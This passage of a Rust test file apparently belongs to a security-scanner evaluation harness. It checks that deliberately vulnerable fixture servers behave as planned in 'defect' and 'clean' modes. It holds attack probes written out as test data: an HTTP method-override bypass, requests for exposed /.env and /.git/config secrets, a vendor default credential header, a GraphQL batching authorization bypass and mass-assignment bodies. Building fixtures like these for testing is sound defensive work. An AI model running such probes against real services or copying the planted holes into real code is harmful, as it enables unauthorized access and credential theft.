                c.put(format!("{u}/admin/orders"))
                    .header("Content-Type", "application/json")
                    .body("{}"),
                401,
                401,
            ),
            (
                "PUT /admin/orders (admin)            [the legitimate path]",
                c.put(format!("{u}/admin/orders"))
                    .header("Authorization", "Bearer admin-token")
                    .header("Content-Type", "application/json")
                    .body("{}"),
                200,
                200,
            ),
            (
                "GET+override:PUT /admin/orders (alice) [override channel, guarded both]",
                c.get(format!("{u}/admin/orders"))
                    .header("Authorization", "Bearer alice-token")
                    .header("X-HTTP-Method-Override", "PUT"),
                403,
                403,
            ),
            (
                "PUT /admin/stats (alice)             [405: verb not served]",
                c.put(format!("{u}/admin/stats"))
                    .header("Authorization", "Bearer alice-token")
                    .header("Content-Type", "application/json")
                    .body("{}"),
                405,
                405,
            ),
            (
                "PUT /orders/9 (alice)                [404: not found]",
                c.put(format!("{u}/orders/9"))
                    .header("Authorization", "Bearer alice-token")
                    .header("Content-Type", "application/json")
                    .body("{}"),
                404,
                404,
            ),
            (
                "PUT /orders/2 (alice; owner: bob)    [owner check, unchanged]",
                c.put(format!("{u}/orders/2"))
                    .header("Authorization", "Bearer alice-token")
                    .header("Content-Type", "application/json")
                    .body("{}"),
                403,
                403,
            ),
            (
                "PUT /orders/1 (alice; her own)       [legitimate update]",
                c.put(format!("{u}/orders/1"))
                    .header("Authorization", "Bearer alice-token")
                    .header("Content-Type", "application/json")
                    .body("{}"),
                200,
                200,
            ),
            (
                "GET /orders (alice)                  [non-privileged surface]",
                c.get(format!("{u}/orders"))
                    .header("Authorization", "Bearer alice-token"),
                200,
                200,
            ),
            (
                "GET /health (anonymous)",
                c.get(format!("{u}/health")),
                200,
                200,
            ),
        ];
        let want = |wd: u16, wc: u16| if clean { wc } else { wd };
        let mut non_admin_2xx = Vec::new();
        for (label, b, wd, wc) in probes {
            let r = b.send().unwrap();
            assert_eq!(
                r.status(),
                want(wd, wc),
                "{mode}: {label} answered {} instead of {}",
                r.status(),
                want(wd, wc)
            );
            if r.status().is_success() && !clean && r.status() == 200 {
                // In defect mode the *only* non-admin 2xx must be the bare-PUT on the admin
                // route -- name it so the invariant below is measured, not assumed.
                if !label.contains("(admin)") && label.starts_with("PUT /admin/orders") {
                    assert!(
                        label.contains("(alice)"),
                        "{mode}: unexpected 200 to a non-admin non-bare-PUT: {label}"
                    );
                    non_admin_2xx.push(label);
                } else if label.contains("(alice)") {
                    // every other alice 2xx in defect mode is the legitimate /orders row or
                    // the GET /orders row; a 2xx on any *admin* path beyond the bare PUT is a
                    // fixture model error, so fail here, not in the eval run.
                    let on_admin = label.contains("/admin/");
                    assert!(
                        !on_admin,
                        "{mode}: defect mode leaked beyond the bare-PUT probe: {label}"
                    );
                }
            }
        }
        assert_eq!(
            non_admin_2xx.len(),
            if clean { 0 } else { 1 },
            "{mode}: in defect mode exactly one non-admin 2xx must exist, the bare-PUT leak; in \
             clean mode none: {non_admin_2xx:?}"
        );
        let _ = non_admin_2xx;
        drop(fx);
    }
    let _ = std::fs::remove_dir_all(&dir);
}

/// The well-known fixture must differ between its two modes in exactly four rows -- the
/// secret-bearing `/.env`, `/.git/config` and their mounted twins `/tenant/v1/.env`,
/// `/tenant/v1/.git/config` -- and in nothing else. Every published RFC 8615 document
/// (root, `/tenant/v1/…`, `/realms/acme/…`) answers 200 in BOTH modes, because RFC 8615
/// says the namespace is public and the deployment flag is supposed to be about dotfiles,
/// not about the identity provider's discovery endpoint. The mounted OIDC document is
/// additionally asserted to carry the exact keys whose *names* (token_endpoint,
/// authorization_endpoint, jwks_uri) once tripped `looks_like_secret_or_config` into a
/// Critical `sensitive_exposure`: the kill-proof removed the `is_sensitive_path` carve-out
/// and the clean suite went red on these two rows, so they must stay shaped like the real
/// thing they emulate.
///
/// The mounted dotfile rows exist because installment 25 planned sensitive-file cases
/// under the spec's declared `servers` base path. Their bodies must be as secret-shaped
/// as the root pair -- the judge (`looks_like_secret_or_config`) is the same code for both
/// and its trigger is the body, so a mounted row without real trigger content would grade
/// as a miss and the suite would silently test a path, not a finding.
///
/// This is also the suites' non-vacuity half: if a fixture edit leaked a `.well-known` 404
/// in clean mode, the suite could pass vacuously (nothing to find because nothing is
/// served); if it leaked the dotfiles in clean mode, `max_false_positives = 0` would fire
/// for the wrong reason. Both are caught here, on the wire, before any eval run.
#[test]
fn well_known_fixture_differs_only_in_the_four_dotfile_rows() {
    let script = crate_root().join("tests/fixtures/well-known/server.py");
    let dir = std::env::temp_dir().join(format!("rh-eval-wkm-{}", std::process::id()));
    std::fs::create_dir_all(&dir).unwrap();
    let c = reqwest::blocking::Client::builder()
        .timeout(Duration::from_secs(5))
        .build()
        .unwrap();

    for clean in [false, true] {
        let mode = if clean { "clean" } else { "defect" };
        let args = if clean {
            vec!["--clean".to_string()]
        } else {
            vec![]
        };
        let log = dir.join(format!("req-{clean}.log"));
        let Some(fx) = start_fixture(&script, &log, &args) else {
            let _ = std::fs::remove_dir_all(&dir);
            return; // no python3 on this machine: skipping is allowed, starting-but-dead is not
        };
        let u = fx.url();
        // (path, expected defect status, expected clean status). Exactly four rows differ:
        // the two root dotfiles and the two dotfiles under the spec's declared base.
        let rows: Vec<(&str, u16, u16)> = vec![
            ("/", 200, 200),
            ("/.env", 200, 404),
            ("/.git/config", 200, 404),
            ("/tenant/v1/.env", 200, 404),
            ("/tenant/v1/.git/config", 200, 404),
            ("/.well-known/openid-configuration", 200, 200),
            ("/.well-known/security.txt", 200, 200),
            ("/.well-known/acme-challenge/tok123", 200, 200),
            ("/tenant/v1/.well-known/openid-configuration", 200, 200),
            ("/realms/acme/.well-known/openid-configuration", 200, 200),
            ("/tenant/v1/.well-known/assetlinks.json", 200, 200),
            // the control that a dot segment is not automatically a leak: never served
            ("/tenant/v1/.aws/credentials", 404, 404),
            // the control on the OTHER mounted namespace: `/realms/acme` is published as a
            // document path but is NOT the spec's declared `servers` base, so installment
            // 25's capability must never probe it and the fixture never serves a dotfile there
            ("/realms/acme/.env", 404, 404),
            ("/realms/acme/.git/config", 404, 404),
            ("/health", 200, 200),
            ("/tenant/v1/health", 200, 200),
            ("/dashboard", 200, 200),
            ("/tenant/v1/orders", 401, 401),
            ("/tenant/v1/orders/1", 401, 401),
            ("/nope", 404, 404),
        ];
        let want = |wd: u16, wc: u16| if clean { wc } else { wd };
        let mut leaked = Vec::new();
        for (path, wd, wc) in rows {
            let resp = c.get(format!("{u}{path}")).send().unwrap();
            let status = resp.status().as_u16();
            assert_eq!(
                status,
                want(wd, wc),
                "{mode}: GET {path} answered {status} instead of {}",
                want(wd, wc)
            );
            // A "leak" here is any 200 whose last-but-not-first dot-segment marks it a
            // sensitive file -- i.e. the four graded rows, and never a `.well-known` doc.
            let is_well_known = path.contains("/.well-known/") || path.ends_with("/.well-known");
            let is_dotfile = path.contains("/.") && !is_well_known;
            if status == 200 && is_dotfile {
                leaked.push(path.to_string());
            }
        }
        assert_eq!(
            leaked,
            if clean {
                Vec::<String>::new()
            } else {
                vec![
                    "/.env".to_string(),
                    "/.git/config".to_string(),
                    "/tenant/v1/.env".to_string(),
                    "/tenant/v1/.git/config".to_string(),
                ]
            },
            "{mode}: the ONLY 200 dotfiles on the target must be the four graded leaks"
        );
        // The two graded bodies must carry the secret shapes the oracle judges on --
        // `looks_like_secret_or_config` fires on these because the redaction proxy
        // recognises DB_PASSWORD / the inline OAuth token, the same proof path as the
        // installment-23 unit test.
        if !clean {
            let env = c.get(format!("{u}/.env")).send().unwrap().text().unwrap();
            assert!(
                env.contains("DB_PASSWORD=") && env.contains("STRIPE_SECRET_KEY="),
                "defect mode: /.env must carry KEY=value secret lines, got {env}"
            );
            let git = c
                .get(format!("{u}/.git/config"))
                .send()
                .unwrap()
                .text()
                .unwrap();
            assert!(
                git.contains("[core]") && git.contains("x-oauth-"),
                "defect mode: /.git/config must carry [core] and an inline token, got {git}"
            );
        }
        // The FP tripwire rows must keep the exact shape that once produced the false
        // positive: an application/json OIDC document whose *key names* the redaction
        // proxy recognises. If these keys ever leave the body, the clean suite stops
        // guarding the carve-out (it would pass vacuously).
        for doc in [
            "/tenant/v1/.well-known/openid-configuration",
            "/realms/acme/.well-known/openid-configuration",
        ] {
            let r = c.get(format!("{u}{doc}")).send().unwrap();
            assert_eq!(r.status(), 200, "{mode}: {doc} must stay published");
            let body = r.text().unwrap();
            for key in [
                "issuer",
                "authorization_endpoint",
                "token_endpoint",
                "jwks_uri",
            ] {
                assert!(
                    body.contains(key),
                    "{mode}: {doc} lost the `{key}` key the redaction proxy triggers on -- \
                     the false-positive this fixture guards can no longer be minted here, \
                     so the clean suite has gone vacuous"
                );
            }
        }
        // Validation strictness on the spec's POST op: the oracle grades `{"title":null}`
        // answering 2xx as "invalid input was accepted" (a Medium the suites refuse to
        // `[[allow]]` for an unrelated reason -- see the FP recorded 2027-01-01). Pin the
        // rejections here so the fixture cannot regress into minting that finding again.
        let post = |body: &str| {
            c.post(format!("{u}/tenant/v1/orders"))
                .header("Authorization", "Bearer alice-token")
                .header("Content-Type", "application/json")
                .body(body.to_string())
                .send()
                .unwrap()
                .status()
                .as_u16()
        };
        assert_eq!(post("{\"title\":null}"), 400, "{mode}: null title");
        assert_eq!(post("{\"title\":12345}"), 400, "{mode}: numeric title");
        assert_eq!(post("{\"id\":1000000}"), 400, "{mode}: server-assigned id");
        assert_eq!(
            post("{\"title\":\"ok\"}"),
            201,
            "{mode}: a valid order must still be created"
        );
        assert_eq!(
            post("{\"role\":\"admin\",\"tenant_id\":\"t1\"}"),
            201,
            "{mode}: a mass-assignment-only body keeps its attributes ignored, not rejected"
        );
        drop(fx);
    }
    let _ = std::fs::remove_dir_all(&dir);
}

/// The `default-secret` pair measures a *comparison*: refuse anonymously, open for the vendor's
/// published default, refuse a wrong value. Everything the two suites can honestly report rests
/// on that table, and prose in `EXPECTED.md` is not a gate -- a fixture edit (a leaked clean mode,
/// a gate that also admits the control, a value comparison that trims or case-folds, a protected
/// route that starts answering 2xx anonymously) would leave both suites printing PASS while they
/// measured something else. So boot both modes and pin the table per row:
///
/// * the two published defaults open both protected routes in **defect** mode and are refused in
///   **clean** mode -- and clean mode still opens for its *own* rotated values, so silence there
///   means "rotated", not "route removed";
/// * the detector's wrong-value controls (`attacks::defaultsecret::wrong_of`, the same function the
///   probe uses, not a copy of its output) are refused in both modes -- if a control opened, the
///   differential could not attribute anything to the header and the class could never honestly
///   Fail;
/// * the anonymous baseline is 401 in both modes; the two spec-declared public routes are 200 in
///   both modes; every non-public status and body is *identical* between modes except the rows the
///   flag is supposed to move;
/// * nothing ever 5xxes (a `server_error` row would compete with the class under test), and no
///   200 body carries a JSON key the sensitive-field oracle looks for (a second finding would be
///   scored as a false positive against a suite that grades one class).
#[test]
fn default_secret_fixture_admits_the_default_only_in_defect_mode() {
    use crate::agent::attacks::defaultsecret::{CANDIDATES, wrong_of};

    let script = crate_root().join("tests/fixtures/default-secret/server.py");
    let dir = std::env::temp_dir().join(format!("rh-eval-dsec-{}", std::process::id()));
    std::fs::create_dir_all(&dir).unwrap();
    let c = reqwest::blocking::Client::builder()
        // No redirect following anywhere in this assertion set: the fixture grants none, and a
        // client that silently followed one would hide a status the table pins.
        .redirect(reqwest::redirect::Policy::none())
        .timeout(Duration::from_secs(5))
        .build()
        .unwrap();

    // The values clean mode accepts. Copied from the fixture on purpose -- see the drift check at
    // the bottom, which fails if the two files ever disagree.
    let rotated = [
        ("serverIdentity", "kx7T-rotated-4417"),
        ("X-API-key", "9f2c44a7de1b0063c5a8fe7231db60e4"),
    ];
    let protected = ["/api/cluster/nodes", "/api/managed/services"];
    let public = ["/api/public/machines", "/api/status"];

    let probe = |clean: bool| -> Vec<(String, u16, String)> {
        let args: Vec<String> = if clean {
            vec!["--clean".to_string()]
        } else {
            vec![]
        };
        let log = dir.join(format!(
            "req-{}.log",
            if clean { "clean" } else { "defect" }
        ));
        let Some(fx) = start_fixture(&script, &log, &args) else {
            panic!("the default-secret fixture must boot for this test to mean anything");
        };
        let base = fx.url();
        let mut out: Vec<(String, u16, String)> = Vec::new();
        let mut hit = |label: String, req: reqwest::blocking::Request| {
            let r = c.execute(req).unwrap();
            let st = r.status().as_u16();
            let body = r.text().unwrap();
            out.push((label, st, body));
        };

        for path in protected {
            // baseline: no identity header at all.
            hit(
                format!("GET {path} anon"),
                c.get(format!("{base}{path}")).build().unwrap(),
            );
            // each shipped candidate, and its wrong-value control, from the shipped list itself.
            for cand in CANDIDATES {
                hit(
                    format!("GET {path} [{}=default]", cand.header),
                    c.get(format!("{base}{path}"))
                        .header(cand.header, cand.default)
                        .build()
                        .unwrap(),
                );
                hit(
                    format!("GET {path} [{}=control]", cand.header),
                    c.get(format!("{base}{path}"))
                        .header(cand.header, wrong_of(cand.default))
                        .build()
                        .unwrap(),
                );
            }
            // the clean mode's own values, and a shape the fixture's header lookup *does* match
            // (case-insensitive name) plus one the value comparison must not (trailing space).
            for (name, value) in rotated {
                hit(
                    format!("GET {path} [{name}=rotated]"),
                    c.get(format!("{base}{path}"))
                        .header(name, value)
                        .build()
                        .unwrap(),
                );
            }
            hit(
                format!("GET {path} [default trailing space]"),
                c.get(format!("{base}{path}"))
                    .header("serverIdentity", "security ")
                    .build()
                    .unwrap(),
            );
            hit(
                format!("GET {path} HEAD anon"),
                c.request(reqwest::Method::HEAD, format!("{base}{path}"))
                    .build()
                    .unwrap(),
            );
        }
        for path in public {
            hit(
                format!("GET {path} anon"),
                c.get(format!("{base}{path}")).build().unwrap(),
            );
            hit(
                format!("GET {path} [default]"),
                c.get(format!("{base}{path}"))
                    .header("serverIdentity", "security")
                    .build()
                    .unwrap(),
            );
        }
        // The refusal must not echo, and a CORS grant must not exist: either would hand a
        // second, unrelated finding to a suite that grades one class.
        hit(
            "OPTIONS / (Access-Control-Allow-Origin)".to_string(),
            c.request(reqwest::Method::OPTIONS, format!("{base}/"))
                .header("Origin", "http://evil.example")
                .build()
                .unwrap(),
        );
        hit(
            "GET / index".to_string(),
            c.get(format!("{base}/")).build().unwrap(),
        );
        hit(
            "GET unknown path".to_string(),
            c.get(format!("{base}/api/cluster/nope")).build().unwrap(),
        );
        hit(
            "POST /api/cluster/nodes".to_string(),
            c.post(format!("{base}/api/cluster/nodes"))
                .header("serverIdentity", "security")
                .build()
                .unwrap(),
        );
        drop(fx);
        out
    };

    let defect = probe(false);
    let clean = probe(true);
    assert_eq!(
        defect.len(),
        clean.len(),
        "the two modes must be probed with the identical request set"
    );

    let find = |rows: &[(String, u16, String)], needle: &str| -> (u16, String) {
        rows.iter()
            .find(|(n, ..)| n == needle)
            .unwrap_or_else(|| panic!("missing probe row in the table: {needle}"))
            .clone()
            .into_tuple_row()
    };
    trait IntoRow {
        fn into_tuple_row(self) -> (u16, String);
    }
    impl IntoRow for (String, u16, String) {
        fn into_tuple_row(self) -> (u16, String) {
            (self.1, self.2)
        }
    }

    for path in protected {
        // (1) baseline refuses, in both modes, identically.
        let (d_st, d_refuse) = find(&defect, &format!("GET {path} anon"));
        let (c_st, c_refuse) = find(&clean, &format!("GET {path} anon"));
        assert_eq!(
            d_st, 401,
            "{path}: anonymous baseline must be refused in defect mode"
        );
        assert_eq!(
            c_st, 401,
            "{path}: anonymous baseline must be refused in clean mode"
        );
        assert_eq!(
            d_refuse, c_refuse,
            "{path}: the refusal differs between modes"
        );
        assert!(
            d_refuse.contains("unauthorized") && !d_refuse.contains("security"),
            "{path}: the refusal body must be a fixed string: {d_refuse}"
        );

        // (2)+(3) each shipped pair: opens in defect, refused in clean; control always refused.
        for cand in CANDIDATES {
            let (d_st, d_body) = find(&defect, &format!("GET {path} [{}=default]", cand.header));
            assert_eq!(
                d_st, 200,
                "{}: the published default of {} must open the route in defect mode",
                path, cand.header
            );
            assert!(
                d_body.contains("\"id\""),
                "{path}: the default opened a route that served no protected body: {d_body}"
            );
            let (c_st, c_body) = find(&clean, &format!("GET {path} [{}=default]", cand.header));
            assert_eq!(
                c_st, 401,
                "{path}: clean mode must refuse the published default of {} (leaked clean mode)",
                cand.header
            );
            assert_eq!(
                c_body, c_refuse,
                "{path}: clean mode's refusal of the published default is not the fixture's one \
                 fixed refusal body -- the suites would be reading a shape difference rather \
                 than the flag"
            );

            let (dc_st, _) = find(&defect, &format!("GET {path} [{}=control]", cand.header));
            let (cc_st, _) = find(&clean, &format!("GET {path} [{}=control]", cand.header));
            assert_eq!(
                dc_st, 401,
                "{path}: the wrong-value control opened the route in defect mode \
                 ({}) -- the differential could not attribute anything to the header",
                cand.header
            );
            assert_eq!(
                cc_st, 401,
                "{path}: the control opened the route in clean mode"
            );
        }

        // clean mode still opens for its own values: silence there means "rotated", not "gone".
        for (name, value) in rotated {
            let (c_st, c_body) = find(&clean, &format!("GET {path} [{name}=rotated]"));
            assert_eq!(
                c_st, 200,
                "{path}: clean mode broke its own legitimate identity value {name}={value}"
            );
            assert!(
                c_body.contains("\"id\""),
                "{path}: clean 200 served no body: {c_body}"
            );
            let (d_st, _) = find(&defect, &format!("GET {path} [{name}=rotated]"));
            assert_eq!(
                d_st, 401,
                "{path}: defect mode accepted the clean mode's value"
            );
        }

        // A value that only *looks* equal must not open: the comparison is exact.
        let (d_st, _) = find(&defect, &format!("GET {path} [default trailing space]"));
        assert_eq!(
            d_st, 401,
            "{path}: a padded default opened the route, so the gate normalises and the control \
             proves nothing"
        );

        // HEAD must not 501 (a 5xx on a probed route would put `server_error` in the report); the
        // header is case-insensitive on the wire, which is what makes `serverIdentity` testable.
        let (d_h, _) = find(&defect, &format!("GET {path} HEAD anon"));
        assert_eq!(
            d_h, 401,
            "{path}: HEAD must reach the same gate: HTTP {d_h}"
        );

        for ((n, dst, dbody), (cn, cst, cbody)) in defect.iter().zip(clean.iter()) {
            assert!(
                *dst < 500,
                "{n}: HTTP {dst} in defect mode -- a 5xx competes with the class"
            );
            assert!(*cst < 500, "{n}: HTTP {cst} in clean mode");
            assert_eq!(n, cn);
            let moved = n.contains("=default]") || n.contains("=rotated]");
            if !moved && !n.contains("=control]") && !n.contains("trailing space") {
                assert_eq!(
                    dst, cst,
                    "{n}: status differs between modes for reasons the flag \
                                       cannot explain"
                );
                assert_eq!(dbody, cbody, "{n}: body differs between modes");
            }
            if *dst == 200 {
                for banned in [
                    "password_hash",
                    "api_key",
                    "apikey",
                    "secret",
                    "cvv",
                    "salt",
                ] {
                    assert!(
                        !dbody.contains(banned),
                        "{n}: a 200 body carries `{banned}`, so a second oracle would fire in a \
                         suite grading one class"
                    );
                }
            }
        }
    }

    for path in public {
        for (rows, mode) in [(&defect, "defect"), (&clean, "clean")] {
            let (st, _) = find(rows, &format!("GET {path} anon"));
            assert_eq!(st, 200, "{path} must be open in {mode} mode: HTTP {st}");
            let (st2, _) = find(rows, &format!("GET {path} [default]"));
            assert_eq!(
                st2, 200,
                "{path} must stay open in {mode} mode with the header on"
            );
        }
    }

    let opt = defect
        .iter()
        .find(|(n, ..)| n.starts_with("OPTIONS"))
        .unwrap();
    assert_eq!(opt.1, 204, "OPTIONS: {opt:?}");
    assert!(
        opt.2.is_empty(),
        "the fixture granted a CORS header: {opt:?}"
    );
    let unk = defect
        .iter()
        .find(|(n, ..)| n == "GET unknown path")
        .unwrap();
    assert_eq!(
        unk.1, 404,
        "an unknown path must 404, never 401 (401 would be attributable)"
    );

    // Drift check: the fixture's accepted-default table must match the shipped candidate list, and
    // the fixture's clean table must be the pair this test asserts. Grepping the fixture source is
    // deliberate -- it is the cheapest thing that fails when someone edits one file and not the
    // other.
    let src = std::fs::read_to_string(&script).unwrap();
    for cand in CANDIDATES {
        assert!(
            src.contains(cand.header.to_lowercase().as_str()) && src.contains(cand.default),
            "fixture no longer names the shipped pair {}: it cannot be measuring this class",
            cand.header
        );
    }
    for (_n, value) in rotated {
        assert!(
            src.contains(value),
            "fixture lost its rotated value {value}"
        );
    }

    let _ = std::fs::remove_dir_all(&dir);
}

/// The pair of rows the whole G10 lane rests on, pinned over real HTTP instead of asserted in prose:
///
/// ```text
///   {"query":"{ accountSummary }"}                  -> null + "Missing scope"   BOTH modes
///   [{"query":"{ x: invoiceLead }"},
///    {"query":"{ y: accountSummary }"}]             -> element 2 served        defect only
///                                                   -> element 2 null + refusal clean only
/// ```
///
/// Every other row is byte-identical between the modes, which is what makes the clean suite a
/// false-positive test rather than a test of a dead feature: the schema still lists both fields,
/// introspection still answers, the low-scope field still resolves, the gated field still refuses.
/// If someone ever made the fixture answer the batch correctly in *defect* mode the
/// `graphql-authority` suite would stop measuring anything, and this test goes red first.
///
/// The assertions are accumulated rather than asserted one-by-one on purpose: the mutation gate
/// (brief deliverable 9) has to report how many pinned rows a fixture mutation breaks, and a test
/// that panics on its first failure cannot answer that. One `panic!` at the end lists every broken
/// row by label, so a mutant says "4 of 22 rows red" rather than hiding behind the first one.
#[test]
fn graphql_authority_fixture_authorizes_per_field_only_in_clean_mode() {
    let script = crate_root().join("tests/fixtures/graphql/server.py");
    let dir = std::env::temp_dir().join(format!("rh-eval-grauth-{}", std::process::id()));
    std::fs::create_dir_all(&dir).unwrap();
    let client = reqwest::blocking::Client::builder()
        .redirect(reqwest::redirect::Policy::none())
        .timeout(Duration::from_secs(5))
        .build()
        .unwrap();

    const AUTH: &str = "/api/authority/graphql";
    const BATCH_OFF: &str = "/api/authority/batched-off/graphql";
    const LOW: &str = "rh-fixture-billing-reader";
    const SCHEMA: &str = r#"{"query":"{__schema{queryType{fields{name}}}}"}"#;
    const TYPENAME_CTRL: &str = r#"{"query":"{__typename}"}"#;
    const SOLO_OK: &str = r#"{"query":"{ x: invoiceLead }"}"#;
    const SOLO_GATED: &str = r#"{"query":"{ y: accountSummary }"}"#;
    const BATCH: &str = r#"[{"query":"{ x: invoiceLead }"},{"query":"{ y: accountSummary }"}]"#;
    const MULTI_OPS: &str =
        r#"{"query":"query A { x: invoiceLead } query B { y: accountSummary }"}"#;

    /// One (label, status, body) row per probe, plus the `X-Fixture-Mode` header of every response.
    fn probe(
        client: &reqwest::blocking::Client,
        script: &Path,
        dir: &Path,
        clean: bool,
    ) -> (Vec<(String, u16, String)>, Vec<String>) {
        let args: Vec<String> = if clean {
            vec!["--authority-only".into(), "--clean".into()]
        } else {
            vec!["--authority-only".into()]
        };
        let log = dir.join(format!(
            "req-{}.log",
            if clean { "clean" } else { "defect" }
        ));
        let Some(fx) = start_fixture(script, &log, &args) else {
            panic!("the graphql authority fixture must boot for this test to mean anything");
        };
        let base = fx.url();
        let mut rows: Vec<(String, u16, String)> = Vec::new();
        let mut modes: Vec<String> = Vec::new();
        let mut post = |label: &str, path: &str, token: Option<&str>, body: &str| {
            let mut req = client
                .post(format!("{base}{path}"))
                .header("Content-Type", "application/json")
                .body(body.to_string());
            if let Some(t) = token {
                req = req.header("Authorization", format!("Bearer {t}"));
            }
            let label = label.to_string();
            let r = client.execute(req.build().unwrap()).unwrap();
            let st = r.status().as_u16();
            modes.push(
                r.headers()
                    .get("x-fixture-mode")
                    .and_then(|v| v.to_str().ok())
                    .unwrap_or("<missing>")
                    .to_string(),
            );
            rows.push((format!("{label} [{path}]"), st, r.text().unwrap()));
        };

        // Executability and schema: what the lane's probe is allowed to know before it decides.
        post("typename", AUTH, Some(LOW), TYPENAME_CTRL);
        post("schema", AUTH, Some(LOW), SCHEMA);
        post("schema batch-off", BATCH_OFF, Some(LOW), SCHEMA);
        // The differential's two halves, solo then batched.
        post("solo readable", AUTH, Some(LOW), SOLO_OK);
        post("solo gated", AUTH, Some(LOW), SOLO_GATED);
        post("batch", AUTH, Some(LOW), BATCH);
        // The route that refuses batched documents, in both modes.
        post("batch refused", BATCH_OFF, Some(LOW), BATCH);
        // The auth layer, and the shapes that must never read as a bypass.
        post("anon", AUTH, None, SOLO_GATED);
        post("anon batch-off", BATCH_OFF, None, BATCH);
        post(
            "unknown token",
            AUTH,
            Some("rh-fixture-not-a-caller"),
            SOLO_GATED,
        );
        post("multi-op doc", AUTH, Some(LOW), MULTI_OPS);
        drop(fx);
        (rows, modes)
    }

    let (defect, defect_modes) = probe(&client, &script, &dir, false);
    let (clean, clean_modes) = probe(&client, &script, &dir, true);
    assert_eq!(
        defect.len(),
        clean.len(),
        "both modes must be probed with the identical request set"
    );
    assert_eq!(defect_modes, vec!["defect"; defect_modes.len()]);
    assert_eq!(clean_modes, vec!["clean"; clean_modes.len()]);

    let mut broken: Vec<String> = Vec::new();
    let mut pin = |ok: bool, what: &str| {
        if !ok {
            broken.push(what.to_string());
        }
    };
    let row = |rows: &[(String, u16, String)], needle: &str| -> (u16, String) {
        let (_, st, body) = rows
            .iter()
            .find(|(label, ..)| label.contains(needle))
            .unwrap_or_else(|| panic!("missing probe row: {needle}"));
        (*st, body.clone())
    };
    let json = |body: &str| -> serde_json::Value {
        serde_json::from_str(body).unwrap_or_else(|e| panic!("not JSON ({e}): {body}"))
    };

    for (rows, mode) in [(&defect, "defect"), (&clean, "clean")] {
        // Introspection lists BOTH names in both modes. Without this row the class could only be
        // measured by hard-coding the fixture's vocabulary, which is what the fixture docstring is
        // explicit about.
        let (st, body) = row(rows, "schema [");
        let v = json(&body);
        let names: Vec<&str> = v["data"]["__schema"]["queryType"]["fields"]
            .as_array()
            .map(|a| a.iter().filter_map(|f| f["name"].as_str()).collect())
            .unwrap_or_default();
        pin(
            st == 200 && names == ["invoiceLead", "accountSummary"],
            &format!("{mode}: introspection must list both field names (HTTP {st}, {names:?})"),
        );
        let (st2, body2) = row(rows, "schema batch-off");
        pin(
            st2 == 200 && body2.contains("invoiceLead"),
            &format!("{mode}: batch-off route must answer introspection too"),
        );

        // Executability control: `{__typename}` resolves, so a null elsewhere is a decision, not a
        // dead endpoint.
        let (st, body) = row(rows, "typename [");
        pin(
            st == 200 && body.contains("__typename") && body.contains("Query"),
            &format!("{mode}: {{__typename}} control must resolve (HTTP {st})"),
        );

        // The readable half resolves, without an errors envelope.
        let (st, body) = row(rows, "solo readable");
        pin(
            st == 200
                && body.contains("invoiceId")
                && !body.contains("Missing scope")
                && !body.contains("errors"),
            &format!("{mode}: the low-scope field must resolve cleanly (HTTP {st})"),
        );

        // THE SAFE ANSWER, identical in both modes: the gated field resolves to null and names the
        // scope it needed. A detector that calls this row a finding is the false positive the clean
        // suite exists to catch.
        let (st, body) = row(rows, "solo gated");
        let v = json(&body);
        pin(
            st == 200
                && v["data"]["y"].is_null()
                && body.contains("Missing scope")
                && body.contains("account:read")
                && v["errors"][0]["path"][0].as_str() == Some("y"),
            &format!("{mode}: solo gated field must be null + Missing scope + path (HTTP {st})"),
        );

        // The route that does not accept array bodies refuses them in both modes -- refusal for
        // "batching" must stay distinguishable from refusal for "this field".
        let (st, _) = row(rows, "batch refused");
        pin(
            st == 400,
            &format!("{mode}: array body on the batch-off route must be HTTP 400, got {st}"),
        );

        // Auth layer: absent and unknown credentials are refused on both routes, and they are
        // refused before any field question is asked.
        for needle in ["anon [", "anon batch-off", "unknown token"] {
            let (st, _) = row(rows, needle);
            pin(
                st == 401,
                &format!("{mode}: {needle} must be HTTP 401, got {st}"),
            );
        }

        // A document with two operations and no operationName is an answer with `errors` and NO
        // `data` key: graphql-js executes nothing, so no reading of it may claim a bypass.
        let (st, body) = row(rows, "multi-op doc");
        let v = json(&body);
        pin(
            st == 200
                && v.get("data").is_none()
                && v["errors"].is_array()
                && body.contains("operation name"),
            &format!("{mode}: multi-op doc must answer errors-only with no data key (HTTP {st})"),
        );
    }

    // The differential itself: element 2 is served in defect mode and refused in clean mode.
    let (_, d_body) = row(&defect, "batch [");
    let (_, c_body) = row(&clean, "batch [");
    let d = json(&d_body);
    let c = json(&c_body);
    pin(
        d.is_array() && d.as_array().is_some_and(|a| a.len() == 2),
        "defect: a JSON-array body must be answered by a 2-element array",
    );
    pin(
        d[0]["data"]["x"].is_object() && d[1]["data"]["y"].is_object(),
        &format!("defect: element 2 must carry the gated value in defect mode: {d_body}"),
    );
    pin(
        c[1]["data"]["y"].is_null() && c_body.contains("Missing scope"),
        &format!("clean: element 2 must be refused in clean mode: {c_body}"),
    );
    pin(
        c[0]["data"]["x"].is_object(),
        "clean: the readable element must still resolve, or clean mode is just dead",
    );

    // Drift guard: the ONLY body that may differ between the two modes is the batch, and the only
    // row that may differ at all is `/health` -- which is not probed here because it reports the
    // mode. If a fixture edit moved any other row, the two eval suites would no longer be measuring
    // one branch of one function.
    let batch_label = defect
        .iter()
        .find(|(label, ..)| label.contains("batch ["))
        .map(|(label, ..)| label.clone())
        .expect("the batch row exists");
    for (d_row, c_row) in defect.iter().zip(clean.iter()) {
        if d_row.0 == batch_label {
            continue;
        }
        pin(
            d_row.1 == c_row.1 && d_row.2 == c_row.2,
            &format!(
                "row {} differs between modes: the flag moved more than the batch",
                d_row.0
            ),
        );
        pin(
            d_row.1 < 500 && c_row.1 < 500,
            &format!(
                "row {} 5xxes: a server_error would compete with the class under test",
                d_row.0
            ),
        );
    }

    // `/health` reports the mode, and the header repeats it: the harness waits on this row.
    let health = |clean: bool| -> (u16, String) {
        let args: Vec<String> = if clean {
            vec!["--authority-only".into(), "--clean".into()]
        } else {
            vec!["--authority-only".into()]
        };
        let log = dir.join(format!("h-{}.log", if clean { "clean" } else { "defect" }));
        let Some(fx) = start_fixture(&script, &log, &args) else {
            panic!("the graphql authority fixture must boot for this test to mean anything");
        };
        let base = fx.url();
        let r = client.get(format!("{base}/health")).send().unwrap();
        let st = r.status().as_u16();
        (st, r.text().unwrap())
    };
    for clean in [false, true] {
        let want = if clean { "clean" } else { "defect" };
        let (st, body) = health(clean);
        pin(
            st == 200 && body.contains("\"ok\"") && body.contains(want),
            &format!("/health must report mode {want}: HTTP {st} {body}"),
        );
    }

    let _ = std::fs::remove_dir_all(&dir);
    assert!(
        broken.is_empty(),
